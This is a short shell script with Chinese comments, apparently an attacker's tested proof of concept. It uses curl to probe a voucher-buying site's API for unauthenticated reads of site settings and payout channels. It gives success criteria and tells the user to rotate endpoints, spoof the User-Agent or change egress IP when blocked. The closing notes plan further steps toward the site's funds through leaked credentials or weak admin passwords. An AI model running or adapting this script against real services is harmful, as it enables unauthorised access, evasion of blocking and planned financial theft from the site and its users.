# voucherbuyer 匿名读取站点配置 + 出款通道清单（只读，无副作用）
# 2026-11-08 实测通过

HOST=api.target96.example.com
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0 Safari/537.36'

# 0) 负控：该接口应 401，用于证明鉴权层存在
curl -sS -o /dev/null -w 'Customer/GetCustomers -> %{http_code}\n' \
 -A "$UA" "https://$HOST/api/Customer/GetCustomers"

# 1) 站点全量配置（匿名 200）
curl -sS -A "$UA" "https://$HOST/api/Setting/GetSettings"
# 实测回显形态（节选）：
# [{"key":"socialMediaLinks","value":"{\"whatsapp\":\"+90...\",\"email\":\"...\"}"},
# {"key":"sellNotes","value":"... Orders are reviewed manually before approval ..."},
# {"key":"maintenanceSaleEnabled","value":"false"},
# {"key":"estimatedTime","value":"3 Days"}]

# 2) 出款通道清单 + 费率（匿名 200）
curl -sS -A "$UA" "https://$HOST/api/TransferMethod/GetTransferMethods"
# 实测回显形态：JSON 数组，元素含 name / 费率字段（feesPercent，字段名以实际回显为准）

# 3) 其余已知需要鉴权的对照组（均 401 空体）
for p in /api/Setting/UpdateSetting /api/Product/GetProductsCp; do
 curl -sS -o /dev/null -w "$p -> %{http_code}\n" -A "$UA" "https://$HOST$p"
done

# - 判据 -
# 200 + JSON 数组且字段有业务含义（key/value、name/费率） ⇒ 未授权读取成立
# 401 / 空体 ⇒ 不成立，换端点或补 UA/换出口

# - 边界（如实记录） -
# 本漏洞只给情报：Setting 里没有密钥/证书；Customer、Product、卖家侧提交卖卡接口均 401，
# 未借此拿到会话或出款能力。后续要打通资金面需另找签名/凭证泄露点或弱口令进后台。
